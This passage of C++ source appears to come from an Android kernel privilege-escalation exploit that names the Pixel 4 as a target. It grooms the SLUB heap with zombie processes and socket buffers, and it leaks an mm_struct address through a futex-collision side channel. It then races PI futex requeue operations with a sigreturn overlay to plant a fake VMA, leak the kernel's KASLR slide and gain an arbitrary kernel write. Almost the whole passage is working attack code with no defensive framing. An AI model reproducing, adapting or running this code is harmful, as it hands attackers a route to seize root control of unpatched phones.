         * starts only after all 72 objects are allocated, so background
         * allocations cannot land in the target slab. */
        for (size_t i = 0; i < g_heap.pre_children.size(); i++)
            g_heap.pre_children[i] = clone_worker_child();
        const pid_t leak_child = clone_leak_child();
        for (size_t i = 0; i < g_heap.post_children.size(); i++)
            g_heap.post_children[i] = clone_worker_child();
        g_leak_start_read = -1;
        g_leak_start_write = -1;
        g_leak_gate_read = -1;
        g_leak_gate_write = -1;
        close(start_gate[0]);
        close(exit_gate[0]);
        for (size_t i = 0; i < g_heap.pre_children.size(); i++) {
            g_heap.pre_memfds[i] = open_proc_mem(g_heap.pre_children[i]);
            (void) kill(g_heap.pre_children[i], SIGKILL);
        }
        g_heap.leak_memfd = open_proc_mem(leak_child);
        for (size_t i = 0; i < g_heap.post_children.size(); i++) {
            g_heap.post_memfds[i] = open_proc_mem(g_heap.post_children[i]);
            (void) kill(g_heap.post_children[i], SIGKILL);
        }
        /* Keep at least one zombie in every four consecutive child slots so
         * each task_struct (8 objects/slab) and sighand (15 objects/slab) slab
         * allocated by the burst stays pinned.  Their order-3 slab pages keep
         * the target mm_struct slab's order-3 buddy allocated until the reclaim
         * SKBs have captured the target page, without retaining dozens of live
         * child processes (Android's phantom-process limit is 32). */
        for (size_t i = 0; i < g_heap.pre_children.size(); i++) {
            if ((i % 4) == 0) {
                wait_for_zombie_noreap(g_heap.pre_children[i]);
            } else {
                kill_and_reap(g_heap.pre_children[i]);
                g_heap.pre_children[i] = 0;
            }
        }
        for (size_t i = 0; i < g_heap.post_children.size(); i++) {
            const size_t burst_index = g_heap.pre_children.size() + 1 + i;
            if ((burst_index % 4) == 0) {
                wait_for_zombie_noreap(g_heap.post_children[i]);
            } else {
                kill_and_reap(g_heap.post_children[i]);
                g_heap.post_children[i] = 0;
            }
        }
        {
            const char release = 1;
            (void) write(start_gate[1], &release, 1);
            close(start_gate[1]);
            (void) write(exit_gate[1], &release, 1);
            close(exit_gate[1]);
        }


        pr_info("[select-spray] finding futex collisions... +%lldms\n", elapsed_ms());
        int32_t leak_status = 0;
        pid_t wp = 0;
        long long last_beat = 0;
        constexpr uint64_t kCollisionTimeoutMs = 120000;
        for (;;) {
            wp = waitpid(leak_child, &leak_status, WNOHANG);
            if (wp == leak_child) break;
            if (wp < 0) {
                pr_warning("waitpid leak child errno=%d\n", errno);
                break;
            }
            const long long waited = elapsed_ms();
            if (static_cast<uint64_t>(waited) >= kCollisionTimeoutMs) {
                pr_warning("leak child stuck >%llums, killing it\n",
                           static_cast<unsigned long long>(kCollisionTimeoutMs));
                kill_and_reap(leak_child);
                wp = leak_child;
                leak_status = -1;
                break;
            }
            if (waited - last_beat >= 2000) {
                last_beat = waited;
                pr_info("[select-spray]   collisions %llds\n", waited / 1000);
            }
            usleep(50000);
        }
        if (wp == leak_child && WIFEXITED(leak_status) && WEXITSTATUS(leak_status) != 0) {
            pr_warning("leak child exit status=%d\n", leak_status);
        }
        if (!lsprivilege::kernelsnitch::context_has_collisions(ks)) {
            pr_warning("[select-spray] futex collisions not found\n");
            lsprivilege::kernelsnitch::context_destroy(ks);
            g_ks_for_child = nullptr;
            cleanup_heap_state(true);
            return 0;
        }
        pr_info("[select-spray] futex collisions found +%lldms\n", elapsed_ms());

        if (scan_hint) {
            const uintptr_t span = 8ULL << 30;
            uintptr_t lo = scan_hint > span ? scan_hint - span : P0_PAGE_OFFSET;
            if (lo < P0_PAGE_OFFSET) lo = P0_PAGE_OFFSET;
            uintptr_t hi = scan_hint + span;
            if (hi < scan_hint) hi = DIRECT_MAP_END;
            lsprivilege::kernelsnitch::context_set_scan_range(ks, lo, hi);
            pr_info("[select-spray] narrowed scan 0x%zx-0x%zx\n", lo, hi);
        }

        const int32_t scan_rc = lsprivilege::kernelsnitch::context_scan(ks);
        const uintptr_t leaked_raw = lsprivilege::kernelsnitch::context_result(ks);
        pr_info("[select-spray] mm_struct leak rc=%d value=0x%zx +%lldms\n",
                scan_rc, leaked_raw, elapsed_ms());
        lsprivilege::kernelsnitch::context_destroy(ks);
        g_ks_for_child = nullptr;
        kernel::pin_to_core(static_cast<size_t>(main_cpu()));

        uintptr_t leaked = leaked_raw | (static_cast<uintptr_t>(0xf) << 56);
        if (leaked == static_cast<uintptr_t>(-1) ||
            leaked < KERNELSNITCH_IDENTITY_START || leaked >= DIRECT_MAP_END) {
            pr_warning("[select-spray] mm_struct leak failed value=0x%zx\n", leaked_raw);
            cleanup_heap_state(true);
            return 0;
        }
        g_heap.mm_addr = leaked;
        if (mm_out) *mm_out = leaked;

        const uintptr_t base = leaked & ~(kOrder3Size - 1);
        if (!build_payload(skb_buffer.get(), base,
                           session::g_exploit_session.profile.sigreturn_layout(),
                           image_base, mode, fixed_value, value_from_fops,
                           value_out)) {
            pr_warning("[select-spray] payload build rejected\n");
            cleanup_heap_state(true);
            return 0;
        }

        int32_t raw_sv[2] = {-1, -1};
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, raw_sv) != 0) {
            pr_warning("[select-spray] socketpair errno=%d\n", errno);
            cleanup_heap_state(true);
            return 0;
        }
        const int32_t hi0 = static_cast<int32_t>(fcntl(raw_sv[0], F_DUPFD_CLOEXEC, 512));
        const int32_t hi1 = static_cast<int32_t>(fcntl(raw_sv[1], F_DUPFD_CLOEXEC, 512));
        close(raw_sv[0]);
        close(raw_sv[1]);
        if (hi0 < 0 || hi1 < 0) {
            if (hi0 >= 0) close(hi0);
            if (hi1 >= 0) close(hi1);
            cleanup_heap_state(true);
            return 0;
        }
        g_heap.reclaim_fd[0] = hi0;
        g_heap.reclaim_fd[1] = hi1;
        g_heap.active = true;

        int32_t sndbuf = 4 << 20;
        setsockopt(g_heap.reclaim_fd[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        const int32_t fl = fcntl(g_heap.reclaim_fd[0], F_GETFL, 0);
        if (fl >= 0) fcntl(g_heap.reclaim_fd[0], F_SETFL, fl | O_NONBLOCK);

        int32_t shaping[2] = {-1, -1};
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, shaping) != 0) {
            cleanup_heap_state(true);
            return 0;
        }
        setsockopt(shaping[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

        struct iovec iov {};
        iov.iov_base = skb_buffer.get();
        iov.iov_len = kReclaimMessageBytes;
        struct msghdr msg {};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;

        const ssize_t shaped = sendmsg(shaping[0], &msg, 0);
        if (shaped != static_cast<ssize_t>(kReclaimMessageBytes)) {
            pr_warning("[select-spray] shaping sendmsg ret=%zd errno=%d\n", shaped, errno);
        }
        create_reclaim_pool();
        kernel::pin_to_core(static_cast<size_t>(main_cpu()));
        for (int32_t i = 0; i < 4; i++) sched_yield();
        for (size_t i = 0; i < g_heap.pre_memfds.size(); i++) {
            if (g_heap.pre_memfds[i] >= 0) {
                close(g_heap.pre_memfds[i]);
                g_heap.pre_memfds[i] = -1;
            }
        }
        for (size_t i = 0; i + 1 < g_heap.post_memfds.size(); i++) {
            if (g_heap.post_memfds[i] >= 0) {
                close(g_heap.post_memfds[i]);
                g_heap.post_memfds[i] = -1;
            }
        }
        for (size_t i = 0; i < g_heap.spray_memfds.size(); i += mm_objs_per_slab) {
            if (g_heap.spray_memfds[i] >= 0) {
                close(g_heap.spray_memfds[i]);
                g_heap.spray_memfds[i] = -1;
            }
        }
        /*
         * Pixel 4 mm_struct slab objects are 896 bytes (<1024), so SLUB's
         * per-CPU partial budget is 13 objects instead of 6.  The pre/post and
         * six spray slabs only put a handful of partial slabs on the per-CPU
         * list, which means the target slab stays frozen there (or is kept on
         * the node partial list below min_partial=5) and is never returned to
         * the buddy allocator.  Free one mm object from each of the eight
         * prepare slabs as well so the CPU partial list exceeds 13 objects;
         * SLUB then unfreezes/drains the earlier slabs to the node partial
         * list, where closing the leak memfd pushes the now-empty target slab
         * out to the buddy allocator for the SKB order-3 reclaim.
         */
        for (size_t i = 0; i < g_heap.prepare_memfds.size(); i += mm_objs_per_slab) {
            if (g_heap.prepare_memfds[i] >= 0) {
                close(g_heap.prepare_memfds[i]);
                g_heap.prepare_memfds[i] = -1;
            }
        }
        close(shaping[0]);
        close(shaping[1]);
        for (int32_t i = 0; i < 4; i++) sched_yield();

        std::vector<int32_t> reclaim_fds;
        if (g_heap.reclaim_fd[0] >= 0) reclaim_fds.push_back(g_heap.reclaim_fd[0]);
        for (int32_t fd : g_heap.reclaim_senders) {
            if (fd >= 0) reclaim_fds.push_back(fd);
        }
        auto send_reclaim_burst = [&](size_t target) -> size_t {
            if (reclaim_fds.empty()) return 0;
            std::vector<unsigned char> active(reclaim_fds.size(), 1);
            size_t count = 0;
            bool progress = true;
            while (count < target && progress) {
                progress = false;
                for (size_t i = 0; i < reclaim_fds.size() && count < target; i++) {
                    if (!active[i]) continue;
                    errno = 0;
                    const ssize_t sent = sendmsg(reclaim_fds[i], &msg, MSG_DONTWAIT);
                    if (sent == static_cast<ssize_t>(kReclaimMessageBytes)) {
                        count++;
                        progress = true;
                    } else {
                        active[i] = 0;
                    }
                }
            }
            return count;
        };

        /* Drain existing high-order blocks while the target slab is still
         * pinned by leak_memfd. */
        const size_t prefilled = send_reclaim_burst(kReclaimPrefillMsgsTarget);
        if (prefilled < kReclaimPrefillMsgsTarget) {
            pr_warning("[select-spray] reclaim prefill=%zu/%zu\n",
                       prefilled, kReclaimPrefillMsgsTarget);
        }
        /* The prefill consumed the warmed kmalloc-4k head objects.  Warm the
         * head cache again while the target is still pinned so the first
         * post-free send cannot allocate a new kmalloc-4k slab (and steal the
         * freshly freed target page) before its order-3 frag is allocated. */
        const size_t warmed_heads = warm_skb_header_caches(skb_buffer.get());
        if (warmed_heads < kReclaimMsgsTarget * 2) {
            pr_warning("[select-spray] post-prefill warmed heads=%zu/%zu\n",
                       warmed_heads, kReclaimMsgsTarget * 2);
        }
        if (g_heap.leak_memfd >= 0) {
            close(g_heap.leak_memfd);
            g_heap.leak_memfd = -1;
        }
        const size_t reclaimed = send_reclaim_burst(kReclaimMsgsTarget);
        if (reclaimed < kReclaimMsgsTarget) {
            pr_warning("[select-spray] reclaim messages=%zu/%zu\n",
                       reclaimed, kReclaimMsgsTarget);
        }
        /* The target page is now held by the reclaim SKBs.  Reap the parked
         * zombies; this releases their task_struct/sighand/signal slabs. */
        reap_children(g_heap.pre_children);
        reap_children(g_heap.post_children);
        pr_info("[select-spray] payload ready base=0x%zx +%lldms\n", base, elapsed_ms());

        for (size_t i = 0; i < g_heap.prepare_children.size(); i++) {
            if (g_heap.prepare_memfds[i] >= 0) {
                close(g_heap.prepare_memfds[i]);
                g_heap.prepare_memfds[i] = -1;
            }
            if (g_heap.prepare_children[i] > 0) {
                kill_and_reap(g_heap.prepare_children[i]);
                g_heap.prepare_children[i] = 0;
            }
        }
        return base;
    }

    void *sigreturn_write_waiter_thread(void *arg) {
        auto *race = static_cast<race::PiRace *>(arg);
        support::disable_rseq_for_thread();
        const int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
        race->waiter_tid.store(tid);

        if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0,
                              nullptr, nullptr, 0) != 0) {
            pr_error("sigwrite waiter lock chain errno=%d\n", errno);
        }
        race->waiter_ready.store(1);
        while (!race->owner_started.load()) {
            usleep(1000);
        }
        struct timespec timeout {};
        clock_gettime(CLOCK_MONOTONIC, &timeout);
        const uint32_t wait_ms =
                session::g_exploit_session.profile.race_route_wait_ms();
        timeout.tv_sec += static_cast<time_t>(wait_ms / 1000);
        timeout.tv_nsec += static_cast<long>(wait_ms % 1000) * 1000000L;
        if (timeout.tv_nsec >= 1000000000L) {
            timeout.tv_sec++;
            timeout.tv_nsec -= 1000000000L;
        }
        race->waiter_waiting.store(1);
        support::futex_op(&race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0,
                          &timeout, &race->target_futex, 0);
        pr_info("sigwrite waiter post-futex\n");

        const PendingSelect pending = g_pending;
        pr_info("sigwrite installing handler\n");
        route::sigreturn_stack::sigreturn_install();
        pr_info("sigwrite handler installed\n");
        auto &overlay = route::sigreturn_stack::state().overlay;
        memset(overlay, 0, sizeof(overlay));
        const size_t o = static_cast<size_t>(
                session::g_exploit_session.profile.sigreturn_layout()
                        .waiter_off.value_or(0xb0));
        if (o + 0x50 <= sizeof(overlay)) {
            put64(overlay, o + 0x00, pending.value);
            put64(overlay, o + 0x08, 0);
            put64(overlay, o + 0x10, pending.target);
            put64(overlay, o + 0x18, pending.value);
            put64(overlay, o + 0x20, 0);
            put64(overlay, o + 0x28, pending.target);
            put64(overlay, o + 0x30, 0);
            put64(overlay, o + 0x38, pending.fake_lock);
            put32(overlay, o + 0x40, static_cast<uint32_t>(FAKE_WAITER_PRIO));
            put64(overlay, o + 0x48, 0);
        }
        route::sigreturn_stack::sigreturn_fire();

        race->consumer_go.store(1);
        uint64_t spins = 0;
        while (race->consumer_go.load() != 0 && spins < 2000000000ULL) {
#if defined(__aarch64__)
            __asm__ volatile("yield" ::: "memory");
#endif
            spins++;
        }
        const int32_t calls = race->consumer_calls.load();
        const int32_t successes = race->consumer_success.load();
        pr_info("sigwrite consumer calls=%d success=%d\n", calls, successes);
        if (calls > 0 && successes > 0) {
            race->route_status = route::RouteStatus{.code = route::ROUTE_OK};
        } else {
            race->route_status = route::RouteStatus{
                .code = route::ROUTE_RETRYABLE, .step = 33, .error_number = 0};
        }
        race->route_done.store(1);
        support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0,
                          nullptr, nullptr, 0);
        while (!race->owner_chain_done.load()) usleep(1000);
        return nullptr;
    }

    bool run_select_race(session::ExploitSession &session,
                         const PendingSelect &pending,
                         bool join_workers = true) {
        race::PiRace &race = session.race;
        if (race.waiter_owner.joinable() || race.owner_owner.joinable() ||
            race.consumer_owner.joinable()) {
            support::fail_stop_dirty_race("sigwrite reset with live PI workers", EBUSY);
        }
        race.wait_futex = 0;
        race.target_futex = 0;
        race.chain_futex = 0;
        race.waiter_ready.store(0, std::memory_order_relaxed);
        race.waiter_waiting.store(0, std::memory_order_relaxed);
        race.owner_started.store(0, std::memory_order_relaxed);
        race.owner_chain_done.store(0, std::memory_order_relaxed);
        race.owner_stop.store(0, std::memory_order_relaxed);
        race.route_done.store(0, std::memory_order_relaxed);
        race.waiter_tid.store(0, std::memory_order_relaxed);
        race.consumer_go.store(0, std::memory_order_relaxed);
        race.consumer_stop.store(0, std::memory_order_relaxed);
        race.consumer_calls.store(0, std::memory_order_relaxed);
        race.consumer_success.store(0, std::memory_order_relaxed);
        race.consumer_inflight.store(0, std::memory_order_relaxed);
        race.consumer_delay_usec = 0;
        race.main_cpu = main_cpu();
        race.consumer_cpu = consumer_cpu();
        race.request = nullptr;
        race.route_status = route::RouteStatus{.code = route::ROUTE_RETRYABLE};
        g_pending = pending;

        int32_t error = race.consumer_owner.start(race::consumer_thread, &race);
        if (error == 0) error = race.owner_owner.start(race::owner_thread, &race);
        if (error == 0) error = race.waiter_owner.start(sigreturn_write_waiter_thread, &race);
        if (error != 0) {
            pr_warning("sigwrite PI thread creation failed errno=%d\n", error);
            race.consumer_stop.store(1);
            race.owner_stop.store(1);
            if (race.owner_owner.joinable()) (void) race.owner_owner.join();
            if (race.consumer_owner.joinable()) (void) race.consumer_owner.join();
            return false;
        }

        while (!race.waiter_waiting.load() || !race.owner_started.load()) {
            usleep(1000);
        }
        usleep(session.profile.race_setup_settle_us());
        errno = 0;
        (void) support::futex_op(&race.wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                 reinterpret_cast<void *>(1), &race.target_futex, 0);

        struct timespec started {};
        clock_gettime(CLOCK_MONOTONIC, &started);
        constexpr double kWriteRouteTimeoutMs = 30000;
        while (!race.route_done.load()) {
            if (runtime_time::runtime_elapsed_ms(&started) >= kWriteRouteTimeoutMs) {
                pr_warning("sigwrite route_done timeout\n");
                break;
            }
            usleep(1000);
        }
        race.consumer_stop.store(1);
        race.owner_stop.store(1);
        const bool ok = race.route_done.load() &&
                        race.route_status.code == route::ROUTE_OK;
        if (!join_workers) {
            /* The caller may have overwritten its mm->mmap; do not let pthread
             * join free thread stacks through VMA lookups. Threads are already
             * stopping (consumer/owner leave); the leak child parks forever. */
            usleep(20000);
            return ok;
        }
        const int32_t waiter_error =
                race.waiter_owner.joinable() ? race.waiter_owner.join() : 0;
        const int32_t owner_error =
                race.owner_owner.joinable() ? race.owner_owner.join() : 0;
        const int32_t consumer_error =
                race.consumer_owner.joinable() ? race.consumer_owner.join() : 0;
        if (waiter_error || owner_error || consumer_error || !race.route_done.load()) {
            pr_warning("sigwrite race teardown error waiter=%d owner=%d consumer=%d done=%d\n",
                       waiter_error, owner_error, consumer_error,
                       race.route_done.load());
            return false;
        }
        return ok;
    }

    bool join_select_race_workers(session::ExploitSession &session) {
        race::PiRace &race = session.race;
        int32_t error = 0;
        if (race.waiter_owner.joinable()) error |= race.waiter_owner.join();
        if (race.owner_owner.joinable()) error |= race.owner_owner.join();
        if (race.consumer_owner.joinable()) error |= race.consumer_owner.join();
        return error == 0;
    }

    bool leak_current_mm(uintptr_t *mm_out) {
        install_exit_thread_handler();
        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        if (cpu_count <= 0) cpu_count = 1;
        auto *ks = lsprivilege::kernelsnitch::context_init(
                kMmLimit, MM_ORDER, static_cast<size_t>(cpu_count),
                KERNELSNITCH_COLLISIONS, 0, static_cast<size_t>(main_cpu()));
        if (!ks) return false;
        lsprivilege::kernelsnitch::context_find_collisions(ks);
        if (!lsprivilege::kernelsnitch::context_has_collisions(ks)) {
            lsprivilege::kernelsnitch::context_destroy(ks);
            return false;
        }
        const int32_t rc = lsprivilege::kernelsnitch::context_scan(ks);
        uintptr_t val = lsprivilege::kernelsnitch::context_result(ks);
        lsprivilege::kernelsnitch::context_destroy(ks);
        kernel::pin_to_core(static_cast<size_t>(main_cpu()));
        val |= static_cast<uintptr_t>(0xf) << 56;
        if (rc != 0 || val == static_cast<uintptr_t>(-1) ||
            val < KERNELSNITCH_IDENTITY_START || val >= DIRECT_MAP_END) {
            pr_warning("own mm leak failed rc=%d val=0x%zx\n", rc, val);
            return false;
        }
        *mm_out = val;
        pr_info("own mm_struct=0x%zx\n", val);
        return true;
    }

    bool read_maps_words(uint32_t *word0, uint32_t *word1,
                         bool *looks_unmodified = nullptr) {
        char buf[1024]{};
        support::UniqueFd fd(open("/proc/self/maps", O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) {
            pr_warning("leak maps open errno=%d\n", errno);
            return false;
        }
        const ssize_t n = read(fd.get(), buf, sizeof(buf) - 1);
        if (n <= 0) {
            pr_warning("leak maps read errno=%d\n", errno);
            return false;
        }
        buf[n] = 0;
        if (looks_unmodified) {
            *looks_unmodified = strstr(buf, "1111222233334444") == nullptr &&
                    strstr(buf, "5555666677778888") == nullptr;
        }
        auto parse_dev = [&](const char *magic, uint32_t *out) -> bool {
            const char *line = strstr(buf, magic);
            if (!line) return false;
            const char *p = strchr(line, ' ');
            if (!p) return false;
            while (*p == ' ') p++;
            /* perms */
            const char *q = strchr(p, ' ');
            if (!q) return false;
            p = q + 1;
            while (*p == ' ') p++;
            /* pgoff */
            q = strchr(p, ' ');
            if (!q) return false;
            p = q + 1;
            while (*p == ' ') p++;
            unsigned int major = 0, minor = 0;
            if (sscanf(p, "%x:%x", &major, &minor) != 2) return false;
            *out = (static_cast<uint32_t>(major) << 20) |
                   (static_cast<uint32_t>(minor) & ((1u << 20) - 1u));
            return true;
        };
        if (!parse_dev("1111222233334444", word0)) {
            pr_warning("leak maps missing low VMA: %.240s\n", buf);
            return false;
        }
        if (!parse_dev("5555666677778888", word1)) {
            pr_warning("leak maps missing high VMA\n");
            return false;
        }
        return true;
    }

    void leak_child_main(int write_fd) {
        session::ExploitSession &session = session::g_exploit_session;
        LeakIpc ipc{};
        uintptr_t value = 0;
        uintptr_t spray_mm = 0;
        uintptr_t own_mm = 0;
        uintptr_t page = 0;
        uint32_t low = 0, high = 0;
        uint64_t binfmt = 0;
        const uintptr_t link_base = KIMAGE_TEXT_BASE;
        const uintptr_t link_elf = link_base + static_cast<uintptr_t>(ELF_FORMAT_OFF);
        uintptr_t slide = 0;
        {
            const bool mm_ok = leak_current_mm(&own_mm);
            terminate_extra_threads();
            if (!mm_ok) {
                pr_warning("leak child own mm leak failed\n");
                goto out_ipc;
            }
        }
        g_leak_owner_mm = own_mm;
        page = prepare_kernel_page(
                PageMode::Leak, 0, false, false, 0, 0, &value, &spray_mm);
        if (!page || !value || !spray_mm) {
            pr_warning("leak child page prepare failed\n");
            goto out_ipc;
        }
        {
            const PendingSelect pending{
                .target = own_mm,  /* mm->mmap at offset 0 */
                .value = value,    /* fake VMA 1 */
                .fake_lock = g_heap.fake_lock,
                .fake_w0 = g_heap.fake_w0,
                .fake_task = g_heap.fake_task,
            };
            bool mapped = false;
            for (int32_t attempt = 1; attempt <= 3; attempt++) {
                if (!run_select_race(session, pending, false)) {
                    pr_warning("leak child sigreturn write failed\n");
                    goto out_ipc;
                }
                bool unmodified = false;
                if (read_maps_words(&low, &high, &unmodified)) {
                    mapped = true;
                    break;
                }
                if (!unmodified) {
                    pr_warning("leak child maps parse failed with fake VMA present\n");
                    goto out_ipc;
                }
                pr_warning("leak child write attempt %d produced no fake VMA; retrying\n",
                           attempt);
                if (!join_select_race_workers(session)) {
                    pr_warning("leak child race worker join failed\n");
                    goto out_ipc;
                }
                usleep(20000);
            }
            if (!mapped) {
                pr_warning("leak child sigreturn write exhausted retries\n");
                goto out_ipc;
            }
        }
        binfmt = static_cast<uint64_t>(low) |
                 (static_cast<uint64_t>(high) << 32);
        if (binfmt < 0xffffff8000000000ULL ||
            static_cast<uintptr_t>(binfmt) < link_elf) {
            pr_warning("leak child bad binfmt=0x%llx low=%08x high=%08x\n",
                       static_cast<unsigned long long>(binfmt), low, high);
            goto out_ipc;
        }
        slide = static_cast<uintptr_t>(binfmt) - link_elf;
        if ((slide & 0x1fffffULL) != 0) {
            pr_warning("leak child unaligned slide=%016zx binfmt=%016llx\n",
                       static_cast<size_t>(slide),
                       static_cast<unsigned long long>(binfmt));
            goto out_ipc;
        }
        ipc.ok = 1;
        ipc.image_base = link_base + slide;
        ipc.mm_hint = own_mm;
        pr_success("leak child binfmt=%016llx slide=%016zx base=%016zx\n",
                   static_cast<unsigned long long>(binfmt),
                   static_cast<size_t>(slide),
                   static_cast<size_t>(ipc.image_base));
out_ipc:
        if (write(write_fd, &ipc, sizeof(ipc)) != static_cast<ssize_t>(sizeof(ipc))) {
            pr_warning("leak child ipc write failed errno=%d\n", errno);
        }
        close(write_fd);
        close_parked_leak_child_fds();
        /* Never exit: this mm now points at the fake VMA page. */
        for (;;) pause();
    }

    bool do_select_write(session::ExploitSession &session, uintptr_t target,
                         uintptr_t fixed_value, bool value_from_fops,
                         bool include_fops, uintptr_t image_base,
                         uintptr_t mm_hint, route::SelectWriteResult *result) {
        uintptr_t value = 0;
        uintptr_t mm_addr = 0;
        const uintptr_t page_base = prepare_kernel_page(
                PageMode::Normal, fixed_value, value_from_fops, include_fops,
                image_base, mm_hint, &value, &mm_addr);
        if (!page_base || !value) return false;
        const PendingSelect pending{
            .target = target,
            .value = value,
            .fake_lock = g_heap.fake_lock,
            .fake_w0 = g_heap.fake_w0,
            .fake_task = g_heap.fake_task,
        };
        if (!run_select_race(session, pending)) return false;
        if (result) {
            result->page_base = page_base;
            result->value = value;
            result->fake_fops = g_heap.fake_fops;
        }
        return true;
    }
} // namespace

namespace lsprivilege::route {
    Status select_stack_leak_kaslr(session::ExploitSession &session,
                                   SelectLeakResult *result) {
#if defined(__ANDROID__)
        if (!result) return false;
        int32_t fds[2] = {-1, -1};
        if (pipe(fds) != 0) {
            pr_warning("select leak pipe failed errno=%d\n", errno);
            return false;
        }
        const pid_t child = fork();
        if (child < 0) {
            pr_warning("select leak fork failed errno=%d\n", errno);
            close(fds[0]);
            close(fds[1]);
            return false;
        }
        if (child == 0) {
            close(fds[0]);
            leak_child_main(fds[1]);
            _exit(1);
        }
        close(fds[1]);
        LeakIpc ipc{};
        ssize_t got = 0;
        while (static_cast<size_t>(got) < sizeof(ipc)) {
            const ssize_t n = read(fds[0],
                                   reinterpret_cast<char *>(&ipc) + got,
                                   sizeof(ipc) - static_cast<size_t>(got));
            if (n <= 0) break;
            got += n;
        }
        close(fds[0]);
        if (got != static_cast<ssize_t>(sizeof(ipc)) || !ipc.ok) {
            pr_warning("select leak child failed got=%zd ok=%d\n", got, ipc.ok);
            return false;
        }
        result->ok = true;
        result->image_base = ipc.image_base;
        result->mm_hint = ipc.mm_hint;
        result->helper_pid = child;
        (void) session;
        return true;
#else
        (void) session;
        (void) result;
        return false;
#endif
    }

    Status select_stack_write(session::ExploitSession &session,
                              uintptr_t target, uintptr_t fixed_value,
                              bool value_from_fops, bool include_fops,
                              uintptr_t image_base, uintptr_t mm_hint,
                              SelectWriteResult *result) {
#if defined(__ANDROID__)
        return do_select_write(session, target, fixed_value, value_from_fops,
                               include_fops, image_base, mm_hint, result);
#else
        (void) session;
        (void) target;
        (void) fixed_value;
        (void) value_from_fops;
        (void) include_fops;
        (void) image_base;
        (void) mm_hint;
        (void) result;
        return false;
#endif
    }

    void select_stack_release_page() {
#if defined(__ANDROID__)
        cleanup_heap_state(true);
#else
        g_heap.active = false;
#endif
    }
} // namespace lsprivilege::route
